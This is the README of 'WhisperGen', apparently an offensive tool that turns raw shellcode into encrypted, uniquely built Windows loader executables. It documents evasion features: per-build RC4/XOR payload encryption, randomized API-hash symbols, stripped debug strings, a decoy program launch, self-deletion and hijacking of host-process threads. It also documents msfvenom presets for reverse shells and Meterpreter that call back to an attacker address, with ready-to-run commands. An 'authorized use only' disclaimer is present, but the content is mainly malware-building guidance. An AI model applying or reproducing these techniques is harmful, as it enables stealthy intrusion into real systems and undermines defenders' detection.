# WhisperGen

```
__        __   _ _   _ ___ ____  ___ ____  _____
\ \      / /__| | | | |_ _|  _ \|_ _/ ___|| ____|
 \ \ /\ / / _ \ | | | || || |_) || |\___ \|  _|
  \ V  V /  __/ | |_| || ||  _ < | | ___) | |___
   \_/\_/ \___|_|\___/___|_| \_\___|____/|_____|
```

WhisperGen is a per-build variant generator for the
[WhisperLoader](https://github.com/Maldev-Academy/WhisperLoader) project template
(MalDev Academy). Given a raw x64 shellcode file, it emits a fully customized,
ready-to-build Visual Studio solution: the payload is embedded **encrypted**
(XOR or RC4, per-build random key + nonce), and flags reconfigure the loader's
behavior, heuristic and static-detection properties.

Built in the Vault 7 payload-builder tradition: every invocation produces a
*unique* build — new GUIDs, new key material, optionally randomized internal
symbol names — and a `build-manifest.json` birth certificate recording exactly
how that variant was made.

> **Authorized use only.** This is educational security tooling for use in
> authorized lab environments (e.g. an isolated VM you own). Running it against
> systems you do not have permission to test is illegal in most jurisdictions.

## How it works

```
shellcode.bin ──> whispergen.py ──> <Name>/                      (on any OS)
                                   ├── <Name>.sln / <Name>/     (patched VS project)
                                   ├── build-manifest.json      (per-build record)
                                   └── build.ps1
                                          │
                                          v  msbuild (Windows, VS2022/VS2026)
                                   x64\Release\<Name>.exe        (single file, ready to run)
```

The generator never modifies the vendored template; it copies it, then patches
the copy at content-addressed anchors:

| Patch site | What changes |
|---|---|
| `Main.c` payload array | replaced with `nonce \|\| encrypt(payload)`; per-build key split across two byte-literals |
| `Main.c` decryptor | injected `DecryptPayloadBlob()` (XOR-LCG or RC4) mirroring the Python implementation |
| `Main.c` wrap sites | wrapped-buffer sizes switch to `PAYLOAD_PLAIN_SIZE`; Writer decrypts before copying |
| `Common.h` | new CRC-32B hash defines + typed imports for flag-selected APIs (`Sleep`, `CreateFileW`, `GetModuleFileNameW`, `LoadLibraryA`, `ShellExecuteW`) |
| `<Name>.sln` / `.vcxproj` | fresh project + solution GUIDs, name, `RootNamespace`, `PlatformToolset`, `legacy_stdio_definitions.lib` |
| `DbgMacros.h` | `_DBG_FORCE` disabled with `--strip-dbg` (all `DBG()` strings vanish from Release binaries) |

## Requirements

- **Python 3.8+** — standard library only, no dependencies.
- **To compile the output:** Windows with Visual Studio 2022 (`v143`) or
  2026 (`v145`) and the *Desktop development with C++* workload (MSVC + MASM).
  The emitted `build.ps1` locates MSBuild via `vswhere` — no IDE needed.

## Quickstart

```bash
# 1. sanity-check the generator (no payload needed)
python3 whispergen.py --selftest          # -> selftest: PASS (xor, rc4)

# 2. generate a variant from raw x64 shellcode
python3 whispergen.py shellcode.bin --name Demo --encrypt rc4 \
    --decoy excel --sleep 3000 --self-delete --strip-dbg --randomize-hash-tokens \
    --no-rwx-reuse --slot teb-tls63

# 3. build on a Windows box (Demo/ copied or cloned there)
powershell -ExecutionPolicy Bypass -File .\build.ps1
#    or, if you run the generator itself on Windows:
python whispergen.py shellcode.bin --name Demo --build
```

### Built-in payload presets

If `msfvenom` is on your PATH you can skip the payload file entirely —
`--preset` renders it for you (needs Metasploit Framework installed):

```bash
# harmless demos
python3 whispergen.py --preset messagebox --name Demo
python3 whispergen.py --preset calc --name Demo
# reverse shells (callback address is mandatory; --lport defaults to 4444)
python3 whispergen.py --preset shell_reverse_tcp --lhost 192.168.122.1
python3 whispergen.py --preset meterpreter_reverse_tcp --lhost 192.168.122.1
```

| Preset | Payload | Notes |
|---|---|---|
| `cmd` | `windows/x64/exec CMD=cmd.exe` | spawns `cmd.exe` (the upstream demo behavior) |
| `calc` | `windows/x64/exec CMD=calc.exe` | spawns Calculator — visually obvious demo |
| `messagebox` | `windows/x64/messagebox` | pops a dialog box; no network |
| `shell_reverse_tcp` | `windows/x64/shell_reverse_tcp` | stageless reverse cmd shell; needs `--lhost` |
| `meterpreter_reverse_tcp` | `windows/x64/meterpreter_reverse_tcp` | stageless Meterpreter; needs `--lhost` |

All presets hardcode `EXITFUNC=thread`: a payload injected into a hijacked
host process must never call `ExitProcess`, or it kills the innocent host
(e.g. `sihost.exe`) when the session ends. `--preset` and a positional
`PAYLOAD` file are mutually exclusive. The manifest records which preset,
lhost and lport produced each build.

Output: `Demo\x64\Release\Demo.exe`.

### What counts as a payload

`PAYLOAD` is **raw position-independent x64 shellcode** — not an `.exe`, not a
script, not text. It must resolve its own imports, contain no hard-coded
addresses, and return cleanly (the hijacked host thread survives). Typical
producers: `msfvenom -f raw`, Donut, or your own C/asm. Anything else executes
as garbage and crashes the target thread.

## CLI reference

```
python3 whispergen.py [PAYLOAD | --preset {calc,cmd,messagebox,
                                           meterpreter_reverse_tcp,shell_reverse_tcp}]
                     [--encrypt {plain,xor,rc4}]
                     [--name NAME] [--out DIR] [--sleep MS] [--self-delete]
                     [--decoy PROGRAM] [--strip-dbg] [--randomize-hash-tokens]
                     [--no-rwx-reuse] [--no-hardened-children]
                     [--slot {peb-spare,peb-ppir,teb-tls63}]
                     [--toolset VER] [--lhost IP] [--lport PORT]
                     [--build] [--selftest]
```
| `--strip-dbg` | heuristic | disable `_DBG_FORCE` so Release builds emit zero debug strings |
| `--randomize-hash-tokens` | static | rename every `CRC32B_*` symbol with a per-build 4-hex infix |
| `--no-rwx-reuse` | static | disable RWX region reuse during target scan |
| `--no-hardened-children` | static | spawn Writer/Flipper without hardened mitigation policies |
| `--slot` | static | APC scratch slot: `peb-spare` (default) / `peb-ppir` / `teb-tls63` |
| `--toolset` | build | MSVC platform toolset, default `v145` (VS2026); `v143` for VS2022 |
| `--build` | build | invoke `build.ps1` via PowerShell after generation (Windows only) |
| `--selftest` | test | full-generation verification suite, ignores PAYLOAD |
| `--preset NAME` | behavior | render payload via msfvenom: `calc`, `cmd`, `messagebox`, `shell_reverse_tcp`, `meterpreter_reverse_tcp` (replaces PAYLOAD file) |
| `--lhost IP` / `--lport PORT` | behavior | callback address/port for reverse presets (default port 4444) |
| `--decoy PROGRAM` | behavior | visibly open a decoy (e.g. `excel`) as a normal, separate process on run — App Paths resolution like the Run dialog; a missing decoy is logged, never fatal |

Every build also gets fresh project/solution GUIDs and a `build-manifest.json`
recording tool version, timestamp, template commit, cipher, key/nonce hex,
payload SHA-256 and all flag values — sufficient to decrypt the embedded blob
offline for analysis or verification.

## Verification

`--selftest` runs the whole pipeline twice (XOR and RC4) on a random 1 KiB
payload with all optional modules enabled, then asserts: Python-side decrypt of
the re-parsed embedded array matches the input byte-for-byte; all wrap sites
were rewritten; `_DBG_FORCE` is commented out; every `CRC32B_` token carries
the random infix; project GUIDs differ from the template and agree between
`.sln` and `.vcxproj`.

```console
$ python3 whispergen.py --selftest
selftest: PASS (xor, rc4)
```

## Repository layout

```
whispergen.py        generator (single file, stdlib only)
WhisperLoader/       vendored upstream template, stripped of .git/
                     pinned at ee48e60 — manifest records the exact commit
references.txt       technique grounding (blogs used while designing the tool)
build-manifest.json  (per generated variant, not this repo)
```

The generator reuses the template's own `Crc32bHasher.py` for CRC-32B values —
one implementation, no duplicated algorithm.

## Credits & licensing

- The generator: MIT (see `LICENSE`).
- `WhisperLoader/` is upstream code by
  [MalDev Academy](https://github.com/Maldev-Academy/WhisperLoader), Apache-2.0,
  unmodified except by the documented generation-time patches. Techniques:
  Thread Name-Calling and TP_DIRECT callback hijacking (hasherezade /
  Check Point Research), indirect syscalls, API hashing.
- Builder conventions inspired by the Vault 7 HIVE/Grasshopper disclosures
  (per-build crypto, self-deleting artifacts, build manifests).
